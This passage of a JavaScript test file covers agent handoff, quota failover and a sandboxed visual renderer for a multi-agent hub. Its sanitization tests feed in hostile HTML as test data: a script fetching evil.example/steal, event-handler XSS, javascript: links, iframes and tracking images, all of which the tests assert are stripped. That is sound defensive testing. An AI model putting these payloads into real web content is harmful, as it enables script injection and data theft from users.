    for (let i = 1; i <= 105; i++) post('Task update ' + i, root.seq);
    post('Other work');
    const hidden = post('Sealed content', root.seq);
    db.db.prepare("UPDATE messages SET meta_json = ? WHERE seq = ?").run('{"blind_sealed":true}', hidden.seq);
    const removed = post('Discarded reply', root.seq);
    db.deleteMessage(removed.seq);
    post('Newest change', root.seq, { managed: true, diff_file_list: [{ path: 'src/demo.js' }], thinking: 'Private trace' });
    const read = (opts = {}, headers = ctx.ownerHeaders) => fetch(ctx.url + '/api/handoff/brief', {
      method: 'POST', headers, body: JSON.stringify({ channel: 'general', reply_to: root.seq, ...opts }),
    });
    for (const headers of [ctx.scopedHeaders, ctx.teammateHeaders]) assert.equal((await read({}, headers)).status, 403);
    assert.equal((await read({ reply_to: hidden.seq })).status, 404);
    assert.equal((await read({ reply_to: removed.seq })).status, 404);
    assert.equal((await read({ channel: 'work' })).status, 404);
    const compact = await (await read({ compact: true })).json();
    assert.match(compact.context, /Keep this goal/);
    assert.match(compact.context, /Task update 102/);
    assert.match(compact.context, /Newest change/);
    assert.doesNotMatch(compact.context, /Task update 101|Other work|Sealed content|Discarded reply|Private trace|demo\.js/);
    const full = await (await read({ include_work: true })).json();
    assert.match(full.context, /Task update 101/);
    assert.match(full.context, /src\/demo\.js/);
    assert.doesNotMatch(full.context, /Other work|Sealed content|Discarded reply|Private trace/);
    assert.equal(full.context_chars, full.context.length);
    assert.ok(full.context.length <= 16000);
  } finally {
    await ctx.close();
  }
});

test('v3.9.0 portable handoff & quota failover: schema fallbackAgents, buildPortableHandoffContext, POST /api/runner/handoff & auto quota_failover without loops', async () => {
  // 3a. Schema validation for fallbackAgents
  const norm = normalizeAgentConfig({
    id: 'claude-main',
    provider: 'claude',
    fallbackAgents: ['@codex', 'Gemini', 'claude-main', 'human', 'codex'],
  });
  assert.deepEqual(norm.fallbackAgents, ['codex', 'gemini']);
  assert.throws(() =>
    normalizeAgentConfig({
      id: 'claude-bad',
      provider: 'claude',
      fallbackAgents: ['bad agent!'],
    }),
  );

  // 3b. Pure buildPortableHandoffContext bounds, goal preservation, claims & omitted seq pointer
  const fakeMsgs = Array.from({ length: 12 }, (_, i) => ({
    seq: i + 1,
    sender: i % 2 === 0 ? 'human' : 'claude',
    channel: 'general',
    kind: 'chat',
    body: i === 0 ? 'GOAL: Ship v3.9.0 cleanly with zero regressions.' : `Turn #${i + 1} detailed progress ${'x'.repeat(180)}`,
  }));
  const handoffCtx = buildPortableHandoffContext(fakeMsgs, {
    fromAgent: 'claude',
    toAgent: 'codex',
    maxChars: 950,
    activeClaims: [{ scope_key: 'backend:handoff', owner: 'claude', target: 'Handoff engine', paths: ['src/runners/**'] }],
  });
  assert.ok(handoffCtx.length <= 950, `handoff context (${handoffCtx.length}) must stay <= maxChars`);
  assert.ok(handoffCtx.includes('GOAL: Ship v3.9.0 cleanly'), 'must preserve original thread goal');
  assert.ok(handoffCtx.includes('backend:handoff'), 'must include active claimed scopes');
  assert.ok(handoffCtx.includes('Turn #12'), 'must prioritize newest turn');
  assert.ok(handoffCtx.includes('Use hub_read(since_seq=1)'), 'must point to omitted seq range via hub_read');

  // 3c. E2E RunnerManager handoff + automatic quota failover + anti-bounce loop
  const receivedPrompts = [];
  class MockHandoffSession extends EventEmitter {
    constructor(provider, opts) {
      super();
      this.provider = provider;
      this.opts = opts;
      this.alive = true;
      this.persistent = true;
    }
    sendTurn(promptText) {
      const id = this.opts.config.id;
      const model = this.opts.config.model || '';
      receivedPrompts.push({ id, model, promptText });
      setTimeout(() => {
        if (!this.alive) return;
        if (model === 'quota-dead' || model === 'quota-dead-backup') {
          this.emit('turn_end', {
            ok: false,
            error: `HTTP 402 Quota exceeded: credit limit reached on ${model}`,
          });
          return;
        }
        const reply = `Completed by @${id} (model=${model || 'default'})`;
        this.emit('text', { delta: reply });
        this.emit('turn_end', { ok: true, resultText: reply });
      }, 15);
    }
    interrupt() {}
    stop() {
      this.alive = false;
    }
  }

  const ctx = await startTestHub({
    runnersEnabled: true,
    runnerSessionFactory: (provider, opts) => new MockHandoffSession(provider, opts),
  });

  try {
    // Create agents: primary-a (exhausts fallbackModels then fails over to backup-b), backup-b (healthy), loop-c & loop-d (both quota-dead)
    for (const cfg of [
      {
        id: 'primary-a',
        provider: 'claude',
        model: 'quota-dead',
        fallbackModels: ['quota-dead-backup'],
        fallbackAgents: ['backup-b'],
      },
      {
        id: 'backup-b',
        provider: 'codex',
        model: 'healthy-codex',
      },
      {
        id: 'loop-c',
        provider: 'claude',
        model: 'quota-dead',
        fallbackAgents: ['loop-d'],
      },
      {
        id: 'loop-d',
        provider: 'codex',
        model: 'quota-dead',
        fallbackAgents: ['loop-c'],
      },
    ]) {
      const res = await fetch(`${ctx.url}/api/runner/agents`, {
        method: 'POST',
        headers: ctx.ownerHeaders,
        body: JSON.stringify(cfg),
      });
      assert.equal(res.status, 201, `failed creating agent ${cfg.id}`);
    }

    // Seed an initial conversation message and active claim
    await fetch(`${ctx.url}/api/messages`, {
      method: 'POST',
      headers: ctx.ownerHeaders,
      body: JSON.stringify({ channel: 'general', body: 'Initial goal: build portable handoff', wake: false }),
    });
    await fetch(`${ctx.url}/api/claims`, {
      method: 'POST',
      headers: ctx.ownerHeaders,
      body: JSON.stringify({ scope_key: 'core:handoff', target: 'Runner handoff', owner: 'primary-a', paths: ['src/runners/manager.mjs'] }),
    });

    // Manual mid-thread handoff via POST /api/runner/handoff
    const teammateHandoff = await fetch(`${ctx.url}/api/runner/handoff`, {
      method: 'POST',
      headers: ctx.teammateHeaders,
      body: JSON.stringify({ from_agent: 'primary-a', to_agent: 'backup-b', channel: 'general', prompt: 'Should fail' }),
    });
    assert.equal(teammateHandoff.status, 403, 'teammate must get 403 on POST /api/runner/handoff');

    const scopedHandoff = await fetch(`${ctx.url}/api/runner/handoff`, {
      method: 'POST',
      headers: ctx.scopedHeaders,
      body: JSON.stringify({ from_agent: 'primary-a', to_agent: 'backup-b', channel: 'general' }),
    });
    assert.equal(scopedHandoff.status, 403, 'scoped token must get 403 on POST /api/runner/handoff');

    const manualRes = await fetch(`${ctx.url}/api/runner/handoff`, {
      method: 'POST',
      headers: ctx.ownerHeaders,
      body: JSON.stringify({
        from_agent: 'primary-a',
        to_agent: 'backup-b',
        channel: 'general',
        prompt: 'Take over and finish tests',
        max_chars: 4000,
      }),
    });
    assert.equal(manualRes.status, 200);
    const manualJson = await manualRes.json();
    assert.equal(manualJson.ok, true);
    assert.equal(manualJson.from_agent, 'primary-a');
    assert.equal(manualJson.to_agent, 'backup-b');
    assert.equal(manualJson.channel, 'general');
    assert.ok(Number.isInteger(manualJson.handoff_seq) && manualJson.handoff_seq > 0);
    assert.ok(manualJson.context_chars > 0 && manualJson.context_chars <= 4000);

    const manualReply = await waitFor(async () => {
      const r = await (await fetch(`${ctx.url}/api/messages?channel=general&limit=30`, { headers: ctx.ownerHeaders })).json();
      return (r.messages || []).find((m) => m.sender === 'backup-b' && m.body.includes('Completed by @backup-b'));
    });
    assert.ok(manualReply, 'backup-b must complete manual handoff turn');
    const handoffPromptEntry = receivedPrompts.find((p) => p.id === 'backup-b' && p.promptText.includes('[Portable Thread Handoff'));
    assert.ok(handoffPromptEntry, 'backup-b must receive portable handoff context');
    assert.ok(handoffPromptEntry.promptText.includes('Initial goal: build portable handoff'));
    assert.ok(handoffPromptEntry.promptText.includes('core:handoff'));

    // A thread can be older than the channel history window, with unrelated work interleaved.
    const { db } = ctx.hub;
    const post = (body, reply_to = null) => db.postMessage({ channel: 'general', sender: 'human', body, reply_to });
    const root = post('ORIGINAL TASK: restore the search filters');
    for (let i = 0; i < 104; i++) post('Other conversation ' + i);
    const reply = post('Only restore the date range', root.seq);
    const request = (opts = {}, preview = false, headers = ctx.ownerHeaders) => fetch(`${ctx.url}/api/runner/handoff${preview ? '/preview' : ''}`, {
      method: 'POST', headers,
      body: JSON.stringify({ channel: 'general', to_agent: 'backup-b', reply_to: reply.seq, ...opts }),
    });
    const latest = () => db.readMessages({ channel: 'general', limit: 1 })[0].seq;
    const beforePreview = latest();
    for (const headers of [ctx.scopedHeaders, ctx.teammateHeaders]) {
      assert.equal((await request({}, true, headers)).status, 403);
    }
    assert.equal((await request({ reply_to: 0 })).status, 400);
    assert.equal((await request({ reply_to: 999999 }, true)).status, 404);
    const preview = await (await request({}, true)).json();
    assert.equal(preview.reply_to, root.seq);
    assert.match(preview.context, /ORIGINAL TASK/);
    assert.doesNotMatch(preview.context, /Other conversation/);
    assert.equal(latest(), beforePreview);
    post('Check keyboard shortcuts too', root.seq);
    const afterChange = latest();
    assert.equal((await request({ context_id: preview.context_id })).status, 409);
    assert.equal(latest(), afterChange, 'stale preview must never publish a handoff');
    const refreshed = await (await request({}, true)).json();
    post('Other conversation continued');
    const scopedRes = await request({ context_id: refreshed.context_id });
    assert.equal(scopedRes.status, 200);
    const scoped = await scopedRes.json();
    await waitFor(() => receivedPrompts.filter((p) => p.id === 'backup-b').length >= 2);
    const scopedPrompt = receivedPrompts.filter((p) => p.id === 'backup-b').at(-1).promptText;
    assert.match(scopedPrompt, /ORIGINAL TASK/);
    assert.match(scopedPrompt, /Only restore the date range/);
    assert.ok(scopedPrompt.includes(refreshed.context));
    assert.equal(scopedPrompt.split('ORIGINAL TASK').length, 2, 'no duplicate raw root');
    assert.doesNotMatch(scopedPrompt, /Other conversation|Initial goal/);
    assert.equal(db.getMessage(scoped.handoff_seq).reply_to, root.seq);
    await waitFor(() => db.getThread(root.seq).replies.some((m) => m.sender === 'backup-b'));
    assert.equal(receivedPrompts.filter((p) => p.id === 'backup-b').length, 2);

    // Automatic quota failover: mention @primary-a -> fails quota-dead -> retries fallbackModels quota-dead-backup -> fails over to @backup-b!
    const beforeCount = receivedPrompts.filter((p) => p.id === 'backup-b').length;
    await fetch(`${ctx.url}/api/messages`, {
      method: 'POST',
      headers: ctx.ownerHeaders,
      body: JSON.stringify({ channel: 'general', body: '@primary-a please investigate quota failover' }),
    });

    const failoverNotice = await waitFor(async () => {
      const r = await (await fetch(`${ctx.url}/api/messages?channel=general&limit=40`, { headers: ctx.ownerHeaders })).json();
      return (r.messages || []).find((m) => m.body.includes('Handed off from @primary-a to @backup-b (quota_failover)'));
    });
    assert.ok(failoverNotice, 'transparent quota_failover handoff message must be posted');

    await waitFor(() => receivedPrompts.filter((p) => p.id === 'backup-b').length > beforeCount);
    const failoverPrompt = receivedPrompts.filter((p) => p.id === 'backup-b').at(-1).promptText;
    assert.match(failoverPrompt, /please investigate quota failover/);
    assert.doesNotMatch(failoverPrompt, /Other conversation|ORIGINAL TASK/);
    assert.ok(
      receivedPrompts.some((p) => p.id === 'primary-a' && p.model === 'quota-dead-backup'),
      'primary-a must exhaust fallbackModels before falling back across agents',
    );

    // Anti-bounce loop check: @loop-c -> fails over once to @loop-d -> @loop-d fails quota -> MUST NOT bounce back to @loop-c!
    await fetch(`${ctx.url}/api/messages`, {
      method: 'POST',
      headers: ctx.ownerHeaders,
      body: JSON.stringify({ channel: 'general', body: '@loop-c test bounce protection' }),
    });

    const loopErrorMsg = await waitFor(async () => {
      const r = await (await fetch(`${ctx.url}/api/messages?channel=general&limit=60`, { headers: ctx.ownerHeaders })).json();
      return (r.messages || []).find((m) => m.sender === 'loop-d' && m.kind === 'alert' && m.body.includes('Run failed'));
    });
    assert.ok(loopErrorMsg, 'second failover agent must surface failure without bouncing back');
    // Wait briefly and verify loop-c was only invoked once
    await new Promise((r) => setTimeout(r, 120));
    assert.equal(receivedPrompts.filter((p) => p.id === 'loop-c').length, 1, 'must never bounce back to original agent');
    assert.equal(receivedPrompts.filter((p) => p.id === 'loop-d').length, 1, 'failover target must run exactly once');
  } finally {
    await ctx.close();
  }
});

// ---------------------------------------------------------------------------
// 4. Sandboxed Visual Replies (hub_render_visual Tool #45 & GET /api/messages/:seq/visual)
// ---------------------------------------------------------------------------

test('v3.9.0 sandboxed visual replies: 45 MCP tools, chart SVG/table, XSS/exfil sanitization & strict CSP endpoint', async () => {
  // 4a. Unit checks on renderSafeVisualHtml
  const barHtml = renderSafeVisualHtml({
    title: 'Latency Breakdown',
    chart: { type: 'bar', labels: ['API', 'DB', 'Cache'], values: [42, 18, 4], unit: 'ms' },
  });
  assert.ok(barHtml.startsWith('<!doctype html>'));
  assert.ok(barHtml.includes('<svg'));
  assert.ok(barHtml.includes('role="img"'));
  assert.ok(barHtml.includes('Latency Breakdown'));
  assert.ok(barHtml.includes('42 ms'));
  assert.ok(!/<script\b/i.test(barHtml));

  const tableHtml = renderSafeVisualHtml({
    title: 'Benchmark Table',
    chart: { type: 'table', labels: ['Suite', 'Pass'], rows: [['v3.9.0', '100%'], ['<script>x</script>', 'ok']] },
  });
  assert.ok(tableHtml.includes('<table'));
  assert.ok(tableHtml.includes('&lt;script&gt;x&lt;/script&gt;'));
  assert.ok(!/<script\b/i.test(tableHtml));

  const hostile = renderSafeVisualHtml({
    title: 'Sanitization Test',
    html: [
      '<div class="card" onclick="alert(1)" style="background:url(https://evil.example/leak.png);color:var(--text)">',
      '<script>fetch("https://evil.example/steal")</script>',
      '<iframe src="https://evil.example"></iframe>',
      '<object data="https://evil.example/x.swf"></object>',
      '<embed src="https://evil.example/x.swf">',
      '<base href="https://evil.example/">',
      '<meta http-equiv="refresh" content="0;url=https://evil.example">',
      '<img src="https://evil.example/track.gif" onerror="alert(2)">',
      '<a href="javascript:alert(3)">click</a>',
      '<a href="https://evil.example/phish">ext</a>',
      '<p>Safe body text</p>',
      '</div>',
    ].join(''),
  });
  assert.ok(hostile.includes('Safe body text'));
  assert.ok(!/<script\b/i.test(hostile));
  assert.ok(!/<iframe\b/i.test(hostile));
  assert.ok(!/<object\b/i.test(hostile));
  assert.ok(!/<embed\b/i.test(hostile));
  assert.ok(!/<base\b/i.test(hostile));
  assert.ok(!/<meta\s+http-equiv/i.test(hostile));
  assert.ok(!/\bonclick\s*=/i.test(hostile));
  assert.ok(!/\bonerror\s*=/i.test(hostile));
  assert.ok(!/javascript:/i.test(hostile));
  assert.ok(!/evil\.example/i.test(hostile));

  // Payload > 128 KiB rejected with 413
  assert.throws(
    () => renderSafeVisualHtml({ title: 'Too Big', html: `<p>${'a'.repeat(130 * 1024)}</p>` }),
    (err) => err?.status === 413,
  );

  // 4b. E2E MCP hub_render_visual + GET /api/messages/:seq/visual
  const ctx = await startTestHub();
  try {
    assert.equal(MCP_TOOLS.length, 45);
    const listRes = await ctx.mcpRpc('tools/list', {}, { id: 1 });
    assert.equal(listRes.status, 200);
    assert.equal(listRes.json.result.tools.length, 45);
    const visualTool = listRes.json.result.tools.find((t) => t.name === 'hub_render_visual');
    assert.ok(visualTool, 'hub_render_visual must be listed in tools/list');
    assert.equal(visualTool.annotations?.readOnlyHint, false);
    assert.equal(visualTool.annotations?.destructiveHint, false);
    assert.equal(visualTool.annotations?.openWorldHint, false);

    // Call hub_render_visual with a bar chart
    const callChart = await ctx.mcpRpc(
      'tools/call',
      {
        name: 'hub_render_visual',
        arguments: {
          channel: 'general',
          title: 'Build Times',
          caption: 'Latest CI timings',
          chart: { type: 'bar', labels: ['Lint', 'Test', 'Bundle'], values: [12, 48, 25], unit: 's' },
        },
      },
      { id: 2 },
    );
    assert.equal(callChart.status, 200);
    assert.equal(callChart.json.result.isError, false);
    const chartData = callChart.json.result.structuredContent;
    assert.equal(chartData.ok, true);
    assert.equal(chartData.channel, 'general');
    assert.equal(chartData.title, 'Build Times');
    assert.equal(chartData.kind, 'chart');
    assert.equal(chartData.visual_url, `/api/messages/${chartData.seq}/visual`);
    assert.ok(chartData.bytes > 200);

    // Bulk message listing omits raw visual_html blob while keeping iframe metadata
    const listMsgs = await (await fetch(`${ctx.url}/api/messages?channel=general`, { headers: ctx.ownerHeaders })).json();
    const msgRow = listMsgs.messages.find((m) => m.seq === chartData.seq);
    assert.ok(msgRow);
    assert.equal(msgRow.meta.has_visual, true);
    assert.equal(msgRow.meta.visual_title, 'Build Times');
    assert.equal(msgRow.meta.visual_kind, 'chart');
    assert.equal(msgRow.meta.visual_bytes, chartData.bytes);
    assert.equal(msgRow.meta.visual_html, undefined, 'bulk listing must not include raw visual_html blob');

    // GET /api/messages/:seq/visual serves strict CSP headers
    const visRes = await fetch(`${ctx.url}${chartData.visual_url}`, { headers: ctx.ownerHeaders });
    assert.equal(visRes.status, 200);
    assert.equal(visRes.headers.get('content-type'), 'text/html; charset=utf-8');
    assert.equal(visRes.headers.get('x-content-type-options'), 'nosniff');
    assert.equal(visRes.headers.get('x-frame-options'), 'SAMEORIGIN');
    const csp = visRes.headers.get('content-security-policy') || '';
    assert.ok(csp.includes("default-src 'none'"));
    assert.ok(csp.includes("script-src 'none'"));
    assert.ok(csp.includes("connect-src 'none'"));
    assert.ok(csp.includes("frame-ancestors 'self'"));
    const visBody = await visRes.text();
    assert.ok(visBody.includes('<svg'));
    assert.ok(visBody.includes('Build Times'));
    assert.ok(visBody.includes('48 s'));

    // Teammate can read visual in allowed channel
    const visTeammate = await fetch(`${ctx.url}${chartData.visual_url}`, { headers: ctx.teammateHeaders });
    assert.equal(visTeammate.status, 200);

    // Unauthenticated request gets 401
    const visUnauth = await fetch(`${ctx.url}${chartData.visual_url}`);
    assert.equal(visUnauth.status, 401);

    // Ordinary text message without visual gets 404
    const plainRes = await fetch(`${ctx.url}/api/messages`, {
      method: 'POST',
      headers: ctx.ownerHeaders,
      body: JSON.stringify({ channel: 'general', body: 'plain text only', wake: false }),
    });
    const plainSeq = (await plainRes.json()).message.seq;
    const noVis = await fetch(`${ctx.url}/api/messages/${plainSeq}/visual`, { headers: ctx.ownerHeaders });
    assert.equal(noVis.status, 404);

    // Call hub_render_visual with hostile HTML -> verify stripped at endpoint
    const callHtml = await ctx.mcpRpc(
      'tools/call',
      {
        name: 'hub_render_visual',
        arguments: {
          title: 'Untrusted Widget',
          html: '<section><script>alert(1)</script><img src="https://evil.test/p.png" onerror="alert(2)"><p>Clean</p></section>',
        },
      },
      { id: 3 },
    );
    assert.equal(callHtml.status, 200);
    const htmlData = callHtml.json.result.structuredContent;
    const htmlVis = await (await fetch(`${ctx.url}${htmlData.visual_url}`, { headers: ctx.ownerHeaders })).text();
    assert.ok(htmlVis.includes('Clean'));
    assert.ok(!/<script\b/i.test(htmlVis));
    assert.ok(!/onerror/i.test(htmlVis));
    assert.ok(!/evil\.test/i.test(htmlVis));
  } finally {
    await ctx.close();
  }
});
